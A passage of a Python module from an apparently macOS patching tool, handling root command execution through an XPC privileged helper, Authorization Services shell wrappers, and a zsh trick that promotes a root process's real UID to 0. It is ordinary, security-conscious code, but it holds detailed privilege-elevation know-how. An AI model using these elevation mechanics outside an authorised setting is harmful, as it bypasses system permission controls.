"""
subprocess_wrapper.py: Wrapper for subprocess module to better handle errors and output
                       Additionally handles our Privileged Helper Tool
"""

import ctypes
import enum
import logging
import math
import plistlib
import subprocess
import os
import tempfile
import threading
import shutil
import time
from . import utilities

from pathlib import Path
from typing import Optional


BRIDGEPATCHER_PRIVILEGED_HELPER = "/Library/PrivilegedHelperTools/com.bridgepatcher.privileged-helper"
BRIDGEPATCHER_PRIVILEGED_HELPER_PLIST = "/Library/LaunchDaemons/com.bridgepatcher.privileged-helper.plist"
BRIDGEPATCHER_PRIVILEGED_HELPER_SERVICE = "com.bridgepatcher.privileged-helper"
_XPC_CONNECTION_MACH_SERVICE_PRIVILEGED = 1 << 1
_XPC_ARRAY_APPEND = ctypes.c_size_t(-1).value
_BLOCK_IS_GLOBAL = 1 << 28
_BLOCK_HAS_SIGNATURE = 1 << 30

# Session-wide administrator credential cache (Issue #356).
#
# Without it every privileged operation that could not go through the Privileged Helper
# Tool - which is every one of them on an unsigned/ad-hoc build, since the helper refuses
# callers without a matching certificate chain - spawned its own
# 'osascript ... with administrator privileges'. AppleScript only caches that
# authorization inside the process that asked for it, and each osascript call is a new
# process, so root patching asked for the password again for nearly every command, plus
# once more for the disk image mounts.
#
# The password is kept in process memory only, never written anywhere, never logged,
# and dropped at exit. Python strings cannot be reliably wiped, so this is a
# convenience/exposure trade-off, not a secure-memory guarantee; the process already
# held the password transiently for the sudo-based DMG mounts before this change.
_sudo_elevation_failed = False
# Set once the helper has reported a non-transient failure (signing/certificates), so we
# stop invoking it for every single command of the session. run_as_root() declares this
# 'global' and reads it before ever assigning it, so it must exist at module level.
_privileged_helper_unusable = False


class PrivilegedHelperErrorCodes(enum.IntEnum):
    """
    Error codes for Privileged Helper Tool.

    Reference:
        ci_tooling/privileged_helper_tool/main.m
    """
    BRIDGEPATCHER_PHT_ERROR_MISSING_ARGUMENTS           = 160
    BRIDGEPATCHER_PHT_ERROR_SET_UID_MISSING             = 161
    BRIDGEPATCHER_PHT_ERROR_SET_UID_FAILED              = 162
    BRIDGEPATCHER_PHT_ERROR_SELF_PATH_MISSING           = 163
    BRIDGEPATCHER_PHT_ERROR_PARENT_PATH_MISSING         = 164
    BRIDGEPATCHER_PHT_ERROR_SIGNING_INFORMATION_MISSING = 165
    BRIDGEPATCHER_PHT_ERROR_INVALID_TEAM_ID             = 166
    BRIDGEPATCHER_PHT_ERROR_INVALID_CERTIFICATES        = 167
    BRIDGEPATCHER_PHT_ERROR_COMMAND_MISSING             = 168
    BRIDGEPATCHER_PHT_ERROR_COMMAND_FAILED              = 169
    BRIDGEPATCHER_PHT_ERROR_CATCH_ALL                   = 170
    BRIDGEPATCHER_PHT_ERROR_COMMAND_NOT_ALLOWED         = 171
    BRIDGEPATCHER_PHT_ERROR_CALLER_NOT_HARDENED         = 172


# Errors that will not go away by retrying within this session: the helper (or the app
# calling it) simply is not signed in a way the helper accepts.
_HELPER_PERMANENT_ERRORS = (
    PrivilegedHelperErrorCodes.BRIDGEPATCHER_PHT_ERROR_SIGNING_INFORMATION_MISSING.value,
    PrivilegedHelperErrorCodes.BRIDGEPATCHER_PHT_ERROR_INVALID_TEAM_ID.value,
    PrivilegedHelperErrorCodes.BRIDGEPATCHER_PHT_ERROR_INVALID_CERTIFICATES.value,
    PrivilegedHelperErrorCodes.BRIDGEPATCHER_PHT_ERROR_CALLER_NOT_HARDENED.value,
)

# Errors where the helper ran fine, verified its caller, and then deliberately refused the
# command itself. These are policy decisions, not malfunctions: the command is not on the
# helper's allowlist (or failed its argument rules, e.g. '/bin/sh -c ...', or resolved to a
# path that is not a regular file). Re-running such a command through an administrator
# prompt would turn the allowlist into a mere speed bump - whatever the helper rejects
# would still end up running as root, one familiar-looking password dialog later. So they
# are returned to the caller as-is and NEVER fall back to any other elevation path.
_HELPER_REFUSAL_ERRORS = (
    PrivilegedHelperErrorCodes.BRIDGEPATCHER_PHT_ERROR_COMMAND_NOT_ALLOWED.value,
    PrivilegedHelperErrorCodes.BRIDGEPATCHER_PHT_ERROR_COMMAND_MISSING.value,
)


class _XPCBlockDescriptor(ctypes.Structure):
    _fields_ = [
        ("reserved", ctypes.c_ulong),
        ("size", ctypes.c_ulong),
        ("signature", ctypes.c_char_p),
        ("layout", ctypes.c_void_p),
    ]


_XPC_EVENT_CALLBACK = ctypes.CFUNCTYPE(None, ctypes.c_void_p, ctypes.c_void_p)
_XPC_FINALIZER = ctypes.CFUNCTYPE(None, ctypes.c_void_p)


class _XPCBlockLiteral(ctypes.Structure):
    _fields_ = [
        ("isa", ctypes.c_void_p),
        ("flags", ctypes.c_int32),
        ("reserved", ctypes.c_int32),
        ("invoke", _XPC_EVENT_CALLBACK),
        ("descriptor", ctypes.POINTER(_XPCBlockDescriptor)),
    ]


_xpc_init_lock = threading.Lock()
_xpc_runtime = None


def _load_xpc():
    """Lazily bind libxpc and libdispatch symbols from /usr/lib/libSystem.B.dylib."""
    global _xpc_runtime
    if _xpc_runtime is not None:
        return _xpc_runtime

    with _xpc_init_lock:
        if _xpc_runtime is not None:
            return _xpc_runtime

        lib = ctypes.CDLL("/usr/lib/libSystem.B.dylib")

        lib.xpc_connection_create_mach_service.argtypes = [ctypes.c_char_p, ctypes.c_void_p, ctypes.c_uint64]
        lib.xpc_connection_create_mach_service.restype = ctypes.c_void_p
        lib.xpc_connection_set_event_handler.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
        lib.xpc_connection_set_event_handler.restype = None
        lib.xpc_connection_set_context.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
        lib.xpc_connection_set_context.restype = None
        lib.xpc_connection_set_finalizer_f.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
        lib.xpc_connection_set_finalizer_f.restype = None
        lib.xpc_connection_activate.argtypes = [ctypes.c_void_p]
        lib.xpc_connection_activate.restype = None
        lib.xpc_connection_cancel.argtypes = [ctypes.c_void_p]
        lib.xpc_connection_cancel.restype = None
        lib.xpc_connection_send_message_with_reply_sync.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
        lib.xpc_connection_send_message_with_reply_sync.restype = ctypes.c_void_p

        lib.xpc_dictionary_create.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t]
        lib.xpc_dictionary_create.restype = ctypes.c_void_p
        lib.xpc_dictionary_set_string.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_char_p]
        lib.xpc_dictionary_set_string.restype = None
        lib.xpc_dictionary_set_bool.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_bool]
        lib.xpc_dictionary_set_bool.restype = None
        lib.xpc_dictionary_set_double.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_double]
        lib.xpc_dictionary_set_double.restype = None
        lib.xpc_dictionary_set_data.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_void_p, ctypes.c_size_t]
        lib.xpc_dictionary_set_data.restype = None
        lib.xpc_dictionary_set_value.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_void_p]
        lib.xpc_dictionary_set_value.restype = None

        lib.xpc_dictionary_get_int64.argtypes = [ctypes.c_void_p, ctypes.c_char_p]
        lib.xpc_dictionary_get_int64.restype = ctypes.c_int64
        lib.xpc_dictionary_get_bool.argtypes = [ctypes.c_void_p, ctypes.c_char_p]
        lib.xpc_dictionary_get_bool.restype = ctypes.c_bool
        lib.xpc_dictionary_get_data.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.POINTER(ctypes.c_size_t)]
        lib.xpc_dictionary_get_data.restype = ctypes.c_void_p
        lib.xpc_dictionary_get_string.argtypes = [ctypes.c_void_p, ctypes.c_char_p]
        lib.xpc_dictionary_get_string.restype = ctypes.c_char_p

        lib.xpc_array_create.argtypes = [ctypes.c_void_p, ctypes.c_size_t]
        lib.xpc_array_create.restype = ctypes.c_void_p
        lib.xpc_array_set_string.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_char_p]
        lib.xpc_array_set_string.restype = None

        lib.xpc_get_type.argtypes = [ctypes.c_void_p]
        lib.xpc_get_type.restype = ctypes.c_void_p
        lib.xpc_release.argtypes = [ctypes.c_void_p]
        lib.xpc_release.restype = None

        lib.dispatch_semaphore_create.argtypes = [ctypes.c_long]
        lib.dispatch_semaphore_create.restype = ctypes.c_void_p
        lib.dispatch_semaphore_signal.argtypes = [ctypes.c_void_p]
        lib.dispatch_semaphore_signal.restype = ctypes.c_long
        lib.dispatch_semaphore_wait.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
        lib.dispatch_semaphore_wait.restype = ctypes.c_long
        lib.dispatch_time.argtypes = [ctypes.c_uint64, ctypes.c_int64]
        lib.dispatch_time.restype = ctypes.c_uint64
        lib.dispatch_retain.argtypes = [ctypes.c_void_p]
        lib.dispatch_retain.restype = None
        lib.dispatch_release.argtypes = [ctypes.c_void_p]
        lib.dispatch_release.restype = None

        error_invalid = ctypes.addressof(ctypes.c_void_p.in_dll(lib, "_xpc_error_connection_invalid"))
        error_interrupted = ctypes.addressof(ctypes.c_void_p.in_dll(lib, "_xpc_error_connection_interrupted"))
        type_dict = ctypes.addressof(ctypes.c_void_p.in_dll(lib, "_xpc_type_dictionary"))
        type_error = ctypes.addressof(ctypes.c_void_p.in_dll(lib, "_xpc_type_error"))
        global_block_isa = ctypes.addressof(ctypes.c_void_p.in_dll(lib, "_NSConcreteGlobalBlock"))

        @_XPC_EVENT_CALLBACK
        def _on_event(_block_ptr, _event_ptr):
            return

        @_XPC_FINALIZER
        def _on_finalize(context_ptr):
            if context_ptr:
                lib.dispatch_semaphore_signal(context_ptr)
                lib.dispatch_release(context_ptr)

        block_desc = _XPCBlockDescriptor(
            0,
            ctypes.sizeof(_XPCBlockLiteral),
            b'v16@?0@"NSObject<OS_xpc_object>"8',
            None,
        )
        # Immortal process-lifetime global block: libxpc's _Block_release() in
        # _xpc_connection_dispose reads handler->flags after the final event
        # callback returns, so the block buffer must never be per-call local memory.
        event_block = _XPCBlockLiteral(
            global_block_isa,
            _BLOCK_IS_GLOBAL | _BLOCK_HAS_SIGNATURE,
            0,
            _on_event,
            ctypes.pointer(block_desc),
        )

        _xpc_runtime = {
            "lib": lib,
            "error_invalid": error_invalid,
            "error_interrupted": error_interrupted,
            "type_dict": type_dict,
            "type_error": type_error,
            "global_block_isa": global_block_isa,
            "on_event": _on_event,
            "on_finalize": _on_finalize,
            "block_desc": block_desc,
            "event_block": event_block,
        }
        return _xpc_runtime


def _xpc_send_request(
    command_args: list,
    stdin_bytes: Optional[bytes],
    merge_stderr: bool,
    capture_stdout: bool,
    capture_stderr: bool,
    timeout: Optional[float],
    service_name: Optional[str] = None,
    mach_flags: Optional[int] = None,
) -> tuple:
    """
    Send one synchronous command request to the Privileged Helper XPC daemon.

    Runs in-process so the kernel delivers this process's own audit_token_t to
    the daemon. Returns (status, payload) where status is one of:
      "ok", "interrupted", "timeout", "unavailable".
    """
    if timeout is not None:
        timeout = float(timeout)
        if math.isnan(timeout):
            raise ValueError("timeout must not be NaN")

    try:
        rt = _load_xpc()
    except OSError as error:
        logging.error(f"Could not load libxpc: {error}")
        return ("unavailable", None)

    lib = rt["lib"]
    svc = (service_name or BRIDGEPATCHER_PRIVILEGED_HELPER_SERVICE).encode("utf-8")
    flags = _XPC_CONNECTION_MACH_SERVICE_PRIVILEGED if mach_flags is None else mach_flags

    msg = lib.xpc_dictionary_create(None, None, 0)
    if not msg:
        return ("unavailable", None)

    args_array = None
    conn = None
    conn_configured = False
    sem = None
    reply = None
    watchdog = None
    watchdog_fired = False
    conn_lock = threading.Lock()
    conn_canceled = False
    conn_released = False

    try:
        lib.xpc_dictionary_set_string(msg, b"command", command_args[0].encode("utf-8"))
        args_array = lib.xpc_array_create(None, 0)
        for arg in command_args[1:]:
            lib.xpc_array_set_string(args_array, _XPC_ARRAY_APPEND, arg.encode("utf-8"))
        lib.xpc_dictionary_set_value(msg, b"arguments", args_array)
        lib.xpc_release(args_array)
        args_array = None

        lib.xpc_dictionary_set_bool(msg, b"merge_stderr", bool(merge_stderr))
        lib.xpc_dictionary_set_bool(msg, b"capture_stdout", bool(capture_stdout))
        lib.xpc_dictionary_set_bool(msg, b"capture_stderr", bool(capture_stderr))
        if stdin_bytes:
            lib.xpc_dictionary_set_data(msg, b"stdin", stdin_bytes, len(stdin_bytes))
        if timeout is not None and math.isfinite(timeout):
            lib.xpc_dictionary_set_double(msg, b"timeout", timeout)

        sem = lib.dispatch_semaphore_create(0)
        if not sem:
            return ("unavailable", None)

        conn = lib.xpc_connection_create_mach_service(svc, None, flags)
        if not conn:
            return ("unavailable", None)
        lib.xpc_connection_set_event_handler(conn, ctypes.byref(rt["event_block"]))
        lib.xpc_connection_set_context(conn, sem)
        lib.xpc_connection_set_finalizer_f(conn, rt["on_finalize"])
        conn_configured = True
        lib.xpc_connection_activate(conn)

        def _cancel_conn(from_watchdog: bool = False) -> None:
            nonlocal conn_canceled, watchdog_fired
            with conn_lock:
                if conn_released or conn_canceled or not conn:
                    return
                if from_watchdog:
                    watchdog_fired = True
                conn_canceled = True
                lib.xpc_connection_cancel(conn)

        if timeout is not None and math.isfinite(timeout):
            # Daemon enforces the command timeout itself; the client watchdog only
            # unblocks if the daemon stops responding altogether.
            watchdog = threading.Timer(max(timeout, 0.1) + 5.0, _cancel_conn, kwargs={"from_watchdog": True})
            watchdog.daemon = True
            watchdog.start()

        reply = lib.xpc_connection_send_message_with_reply_sync(conn, msg)

        if watchdog is not None:
            watchdog.cancel()

        if not reply:
            return ("timeout" if watchdog_fired else "unavailable", None)

        reply_type = lib.xpc_get_type(reply)
        if reply_type == rt["type_error"]:
            if watchdog_fired:
                return ("timeout", None)
            if reply == rt["error_interrupted"]:
                return ("interrupted", None)
            return ("unavailable", None)

        if reply_type != rt["type_dict"]:
            return ("unavailable", None)

        def _get_bytes(key: bytes) -> bytes:
            length = ctypes.c_size_t(0)
            ptr = lib.xpc_dictionary_get_data(reply, key, ctypes.byref(length))
            if ptr and length.value > 0:
                return ctypes.string_at(ptr, length.value)
            return b""

        err_msg_ptr = lib.xpc_dictionary_get_string(reply, b"error_message")
        payload = {
            "helper_error": int(lib.xpc_dictionary_get_int64(reply, b"helper_error")),
            "exit_code": int(lib.xpc_dictionary_get_int64(reply, b"exit_code")),
            "termination_signal": int(lib.xpc_dictionary_get_int64(reply, b"termination_signal")),
            "timed_out": bool(lib.xpc_dictionary_get_bool(reply, b"timed_out")),
            "stdout": _get_bytes(b"stdout"),
            "stderr": _get_bytes(b"stderr"),
            "error_message": err_msg_ptr.decode("utf-8", errors="replace") if err_msg_ptr else "",
        }
        return ("ok", payload)
    finally:
        if watchdog is not None:
            watchdog.cancel()
        if reply:
            lib.xpc_release(reply)
        if args_array:
            lib.xpc_release(args_array)
        if msg:
            lib.xpc_release(msg)
        if conn:
            if not conn_configured:
                lib.xpc_connection_set_event_handler(conn, ctypes.byref(rt["event_block"]))
                lib.xpc_connection_set_context(conn, sem)
                lib.xpc_connection_set_finalizer_f(conn, rt["on_finalize"])
            lib.dispatch_retain(sem)
            lib.xpc_connection_activate(conn)
            with conn_lock:
                if not conn_canceled:
                    conn_canceled = True
                    lib.xpc_connection_cancel(conn)
                conn_released = True
                lib.xpc_release(conn)
            # Wait for _xpc_connection_dispose to finish delivering XPC_ERROR_CONNECTION_INVALID,
            # releasing event_block, and running the connection finalizer (which signals and
            # releases its retained reference to sem).
            lib.dispatch_semaphore_wait(sem, lib.dispatch_time(0, 2_000_000_000))
            lib.dispatch_release(sem)
        elif sem:
            lib.dispatch_release(sem)


def run(*args, **kwargs):
    """
    Basic subprocess.run wrapper.
    """
    return subprocess.run(*args, **kwargs)


def _normalize_arg(arg) -> str:
    if isinstance(arg, os.PathLike):
        arg = os.fspath(arg)
    if isinstance(arg, (bytes, bytearray)):
        return os.fsdecode(bytes(arg))
    return str(arg)


def _run_via_privileged_helper(command: list, **kwargs) -> Optional[subprocess.CompletedProcess]:
    """
    Run 'command' as root through the Privileged Helper XPC LaunchDaemon,
    without any password prompt.

    Returns the CompletedProcess when the helper ran the command, or when it
    deliberately refused the command (refusals never fall back to an
    administrator prompt). Returns None when the helper daemon is missing,
    unavailable, or permanently rejected this build - only then may the caller
    fall back to the administrator prompt.
    """
    global _privileged_helper_unusable

    if _privileged_helper_unusable:
        return None
    if not Path(BRIDGEPATCHER_PRIVILEGED_HELPER).exists() or not Path(BRIDGEPATCHER_PRIVILEGED_HELPER_PLIST).exists():
        logging.warning(
            f"Privileged Helper Tool not installed at {BRIDGEPATCHER_PRIVILEGED_HELPER} "
            f"(daemon plist: {BRIDGEPATCHER_PRIVILEGED_HELPER_PLIST})."
        )
        return None

    normalized = [_normalize_arg(arg) for arg in command]
    if not normalized:
        return None

    text_mode = bool(kwargs.get("text") or kwargs.get("universal_newlines") or kwargs.get("encoding") or kwargs.get("errors"))
    encoding = kwargs.get("encoding") or "utf-8"
    errors = kwargs.get("errors") or "replace"

    capture_output = bool(kwargs.get("capture_output", False))
    stdout_spec = kwargs.get("stdout")
    stderr_spec = kwargs.get("stderr")
    merge_stderr = stderr_spec == subprocess.STDOUT
    capture_stdout = capture_output or stdout_spec == subprocess.PIPE
    capture_stderr = (not merge_stderr) and (capture_output or stderr_spec == subprocess.PIPE)
    timeout = kwargs.get("timeout")

    def _format_stream(raw: bytes, captured: bool):
        if not captured:
            return None
        if text_mode:
            return raw.decode(encoding, errors)
        return raw

    def _build_refusal_result(returncode: int, err_bytes: bytes, raw_stdout: bytes = b"") -> subprocess.CompletedProcess:
        if merge_stderr:
            combined = raw_stdout + err_bytes if raw_stdout else err_bytes
            out_val = _format_stream(combined, capture_stdout)
            err_val = None
        else:
            out_val = _format_stream(raw_stdout, capture_stdout)
            err_val = _format_stream(err_bytes, capture_stderr)
        if kwargs.get("check"):
            raise subprocess.CalledProcessError(returncode, command, output=out_val, stderr=err_val)
        return subprocess.CompletedProcess(
            args=command,
            returncode=returncode,
            stdout=out_val,
            stderr=err_val,
        )

    if any("\x00" in arg for arg in normalized):
        logging.error("Privileged Helper Tool refused argument containing NUL byte.")
        return _build_refusal_result(
            PrivilegedHelperErrorCodes.BRIDGEPATCHER_PHT_ERROR_COMMAND_NOT_ALLOWED.value,
            b"Argument contains NUL byte",
        )

    try:
        for arg in normalized:
            arg.encode("utf-8")
    except UnicodeEncodeError:
        logging.error("Privileged Helper Tool refused non-UTF-8 argument.")
        return _build_refusal_result(
            PrivilegedHelperErrorCodes.BRIDGEPATCHER_PHT_ERROR_COMMAND_NOT_ALLOWED.value,
            b"Invalid UTF-8 argument",
        )

    if timeout is not None:
        timeout_val = float(timeout)
        if math.isnan(timeout_val):
            raise ValueError("timeout must not be NaN")
        if timeout_val <= 0:
            raise subprocess.TimeoutExpired(cmd=command, timeout=timeout)

    raw_input = kwargs.get("input")
    if raw_input is None:
        stdin_bytes = None
    elif isinstance(raw_input, (bytes, bytearray)):
        stdin_bytes = bytes(raw_input)
    else:
        stdin_bytes = str(raw_input).encode(encoding, errors)

    status, payload = _xpc_send_request(
        normalized,
        stdin_bytes=stdin_bytes,
        merge_stderr=merge_stderr,
        capture_stdout=capture_stdout,
        capture_stderr=capture_stderr,
        timeout=timeout,
    )
    if status == "interrupted":
        # Daemon may have restarted (idle exit or self-update); retry once.
        status, payload = _xpc_send_request(
            normalized,
            stdin_bytes=stdin_bytes,
            merge_stderr=merge_stderr,
            capture_stdout=capture_stdout,
            capture_stderr=capture_stderr,
            timeout=timeout,
        )

    if status == "timeout":
        raise subprocess.TimeoutExpired(cmd=command, timeout=timeout)
    if status != "ok" or payload is None:
        logging.warning("Privileged Helper Tool XPC service is unavailable, falling back to administrator prompt.")
        return None

    stdout_val = _format_stream(payload["stdout"], capture_stdout)
    stderr_val = _format_stream(payload["stderr"], capture_stderr)

    if payload["timed_out"]:
        raise subprocess.TimeoutExpired(cmd=command, timeout=timeout, output=stdout_val, stderr=stderr_val)

    helper_error = payload["helper_error"]
    if helper_error != 0:
        _helper_error = __resolve_privileged_helper_errors(helper_error) or str(helper_error)
        err_msg = payload["error_message"]
        detail = f": {err_msg}" if err_msg else ""
        if helper_error in _HELPER_REFUSAL_ERRORS:
            logging.error(
                f"Privileged Helper Tool refused to run {normalized[0]} ({_helper_error}){detail}, "
                "not retrying with administrator privileges."
            )
            refusal_err = payload["stderr"] or err_msg.encode(encoding, errors)
            return _build_refusal_result(helper_error, refusal_err, raw_stdout=payload["stdout"])
        if helper_error in _HELPER_PERMANENT_ERRORS:
            _privileged_helper_unusable = True
            logging.error(
                f"Privileged Helper Tool rejected this build ({_helper_error}){detail}, "
                "not using it for the rest of this session."
            )
        else:
            logging.error(f"Privileged Helper Tool failed ({_helper_error}){detail}")
        return None

    term_signal = payload["termination_signal"]
    returncode = -term_signal if term_signal else payload["exit_code"]
    result = subprocess.CompletedProcess(
        args=command,
        returncode=returncode,
        stdout=stdout_val,
        stderr=stderr_val,
    )
    if kwargs.get("check") and returncode != 0:
        raise subprocess.CalledProcessError(returncode, command, output=stdout_val, stderr=stderr_val)
    return result


def _validate_root_command(command) -> list:
    """Validate an argv sequence destined for root execution."""
    cmd_list = list(command)
    if not cmd_list:
        raise ValueError("command must not be empty")
    first_arg = _normalize_arg(cmd_list[0])
    if not Path(first_arg).exists():
        raise FileNotFoundError(f"File not found: {first_arg}")
    for arg in cmd_list:
        if "\x00" in _normalize_arg(arg):
            raise ValueError("command argument must not contain NUL bytes")
    return cmd_list


def is_authorization_canceled(result: Optional[subprocess.CompletedProcess]) -> bool:
    """Return True when an Authorization Services call was canceled by the user."""
    if result is None or result.returncode != 1:
        return False
    stdout = __to_text(result.stdout).strip() if result.stdout is not None else ""
    stderr = __to_text(result.stderr).strip() if result.stderr is not None else ""
    return stdout == "User canceled the request" and not stderr


def run_as_root(*args, **kwargs):
    """
    Run subprocess as root.

    Note: Full path to first argument is required.
    Helper tool does not resolve PATH.

    Always returns a CompletedProcess - callers (notably run_as_root_and_verify()
    and verify()) dereference .returncode unconditionally, so returning None here
    would turn a handled failure into an AttributeError.
    """
    reason: str = "BridgePatcher needs your administrative password to run a command"
    # Check if first argument exists
    first_arg = _normalize_arg(args[0][0])
    if not Path(first_arg).exists():
        raise FileNotFoundError(f"File not found: {first_arg}")

    _command = list(args[0])

    # If we are already running as root (e.g. launched via sudo), bypass the Helper Tool
    if os.geteuid() == 0:
        return subprocess.run([bytes(a) if isinstance(a, bytearray) else a for a in _command], **kwargs)

    result = _run_via_privileged_helper(_command, **kwargs)
    if result is not None:
        return result
    # Native macOS prompt, but through the synchronous wrapper: calling
    # utilities.get_admin_permission() directly returns as soon as the command has
    # been *started*, always reports success and drops its output, so sequential
    # root-patching steps (rm, then cp, then verify) raced each other.
    return _run_via_authorization_services(_command, reason=reason, **kwargs)


def run_as_root_with_app_tcc(*args, **kwargs) -> subprocess.CompletedProcess:
    """
    Run subprocess as root while preserving this app as the TCC responsible process.

    Bypasses the Privileged Helper XPC LaunchDaemon: launchd-owned daemons without an
    Apple Team ID cannot be mapped back to BridgePatcher.app by tccd, causing macOS to
    silently deny kTCCServiceSystemPolicyRemovableVolumes (EPERM) when tools such as
    createinstallmedia write to external volumes. AuthorizationExecuteWithPrivileges
    runs via security_authtrampoline without disclaiming responsibility, so macOS
    prompts for and honors BridgePatcher.app's removable-volume permission.
    """
    _command = _validate_root_command(args[0])
    reason = kwargs.pop("reason", None) or "BridgePatcher needs your administrative password to run a command"

    if os.geteuid() == 0:
        return subprocess.run([bytes(a) if isinstance(a, bytearray) else a for a in _command], **kwargs)

    return _run_via_authorization_services(_command, reason=reason, **kwargs)


def run_sequence_as_root_with_app_tcc(commands: list, **kwargs) -> subprocess.CompletedProcess:
    """
    Run an ordered sequence of root commands under a single Authorization Services
    prompt while preserving this app as the TCC responsible process.

    Validates all commands before prompting, stops at the first non-zero exit status,
    and returns the failing step's CompletedProcess (or the final step's result when
    every command succeeds). Canceling the prompt aborts before any command runs.
    """
    if not commands:
        raise ValueError("commands must not be empty")
    validated_commands = [_validate_root_command(cmd) for cmd in commands]
    reason = kwargs.pop("reason", None) or "BridgePatcher needs your administrative password to run a command"

    if os.geteuid() == 0:
        result = None
        for cmd in validated_commands:
            result = subprocess.run([bytes(a) if isinstance(a, bytearray) else a for a in cmd], **kwargs)
            if result.returncode != 0:
                return result
        return result

    return _run_sequence_via_authorization_services(validated_commands, reason=reason, **kwargs)


def run_as_root_without_prompt(*args, **kwargs) -> Optional[subprocess.CompletedProcess]:
    """
    Run subprocess as root only when it can succeed without showing an
    administrator password prompt (already root, or via the Privileged Helper
    XPC LaunchDaemon). Returns None when elevation would require a prompt.
    """
    first_arg = _normalize_arg(args[0][0])
    if not Path(first_arg).exists():
        raise FileNotFoundError(f"File not found: {first_arg}")

    _command = list(args[0])

    if os.geteuid() == 0:
        return subprocess.run([bytes(a) if isinstance(a, bytearray) else a for a in _command], **kwargs)

    return _run_via_privileged_helper(_command, **kwargs)


# AuthorizationExecuteWithPrivileges (security_authtrampoline) launches tools with
# euid=0 and the caller's ruid (e.g. 501). On macOS, /bin/sh -p (bash) preserves
# euid=0 and ignores untrusted $ENV/$BASH_ENV, but restores ruid to the caller's
# UID via setreuid(). Tools like kmutil that move files into restricted directories
# (/Library/KernelCollections) fail with error 71 ("You don't have permission")
# unless ruid is also 0. When euid==0 and ruid!=0, promote via /bin/zsh -f -p
# (whose GID=0/UID=0 assignments call setgid(0)/setuid(0)) and clear user TMPDIR.
_AUTH_SERVICES_PROMOTE = (
    'if [ "$(/usr/bin/id -u)" -eq 0 ] && [ "$(/usr/bin/id -ru)" -ne 0 ] && [ -x /bin/zsh ]; then '
    '/bin/zsh -f -p -c \'GID=0 2>/dev/null; UID=0; unset TMPDIR; export HOME=/var/root; exec -- "$@"\' bridgepatcher-root "$@"; '
    'else "$@"; fi'
)

# Wrapper run as root by _run_via_authorization_services(). Constant script, the real
# command is passed as positional parameters ("$@"), so no argument is ever re-parsed
# by the shell. 'set -C' (noclobber) opens the result files with O_EXCL, so a file or
# symlink planted at one of those paths makes the redirection fail instead of letting
# root write through it.
_AUTH_SERVICES_WRAPPER = (
    'set -C; out="$1"; err="$2"; st="$3"; shift 3; '
    f'( {_AUTH_SERVICES_PROMOTE} ) <"/dev/null" >"$out" 2>"$err"; rc=$?; '
    'printf "%s\\n" "$rc" >"$st"'
)

# Multi-command equivalent of _AUTH_SERVICES_WRAPPER. Arguments arrive as
# "<work_dir> <status_path> <argc_0> <cmd_0...> <argc_1> <cmd_1...> ...".
# Each step slices its own argv strictly via positional rotation (no eval or
# word splitting) and writes to distinct per-step stdout/stderr files under
# 'set -C' (O_EXCL). Stops on the first non-zero exit code.
_AUTH_SERVICES_SEQUENCE_WRAPPER = (
    'set -C; dir="$1"; st="$2"; shift 2; idx=0; rc=0; '
    'while [ "$#" -gt 0 ]; do '
    'n="$1"; shift; '
    '( drop=$(($# - n)); '
    'if [ "$drop" -gt 0 ]; then '
    'i=0; while [ "$i" -lt "$n" ]; do set -- "$@" "$1"; shift; i=$((i + 1)); done; '
    'shift "$drop"; '
    'fi; '
    f'{_AUTH_SERVICES_PROMOTE} ) <"/dev/null" >"$dir/stdout.$idx" 2>"$dir/stderr.$idx"; '
    'rc=$?; '
    'if [ "$rc" -ne 0 ]; then break; fi; '
    'shift "$n"; idx=$((idx + 1)); '
    'done; '
    'if [ "$rc" -eq 0 ] && [ "$idx" -gt 0 ]; then idx=$((idx - 1)); fi; '
    'printf "%s %s\\n" "$idx" "$rc" >"$st"'
)


def _format_auth_services_result(
    command: list,
    return_code: int,
    stdout: bytes,
    stderr: bytes,
    kwargs: dict,
) -> subprocess.CompletedProcess:
    if kwargs.get("stderr") == subprocess.STDOUT:
        stdout, stderr = stdout + stderr, None
    elif kwargs.get("stderr") != subprocess.PIPE and not kwargs.get("capture_output"):
        stderr = None
    if kwargs.get("stdout") != subprocess.PIPE and not kwargs.get("capture_output"):
        stdout = None
    if kwargs.get("text") or kwargs.get("universal_newlines") or kwargs.get("encoding") or kwargs.get("errors"):
        encoding = kwargs.get("encoding") or "utf-8"
        errors = kwargs.get("errors") or "replace"
        stdout = stdout.decode(encoding, errors) if stdout is not None else None
        stderr = stderr.decode(encoding, errors) if stderr is not None else None

    result = subprocess.CompletedProcess(args=command, returncode=return_code, stdout=stdout, stderr=stderr)
    if kwargs.get("check") and return_code != 0:
        raise subprocess.CalledProcessError(return_code, command, stdout, stderr)
    return result


def _run_via_authorization_services(command: list, timeout: Optional[float] = None, **kwargs) -> subprocess.CompletedProcess:
    """
    Run 'command' as root through Authorization Services and wait for it to finish.

    AuthorizationExecuteWithPrivileges() returns as soon as the tool has been *started*
    and never reports its exit status, so calling utilities.get_admin_permission() with
    the command directly made run_as_root() asynchronous and always "successful":
    install.py's "rm -rf EFI/OC" could still be running while "cp -r" started, and the
    post-copy existence check ran before cp had copied anything ("EFI/OC or System is
    missing on the target after copy"). Instead, a small /bin/sh wrapper runs the
    command, stores stdout/stderr/exit status in a private temporary directory, and we
    wait for the status file. The result is a normal, synchronous CompletedProcess.
    """
    command = [os.fspath(arg) if isinstance(arg, os.PathLike) else arg for arg in command]
    if timeout is not None:
        timeout = float(timeout)
        if math.isnan(timeout):
            raise ValueError("timeout must not be NaN")
        if timeout <= 0:
            raise subprocess.TimeoutExpired(command, timeout)

    work_dir = tempfile.mkdtemp(prefix="bridgepatcher-elevated-")
    out_path = os.path.join(work_dir, "stdout")
    err_path = os.path.join(work_dir, "stderr")
    status_path = os.path.join(work_dir, "status")
    try:
        reason = kwargs.get("reason", "BridgePatcher needs your administrative permission")
        # Pass -p (privileged mode) so macOS /bin/sh preserves euid=0 and ignores
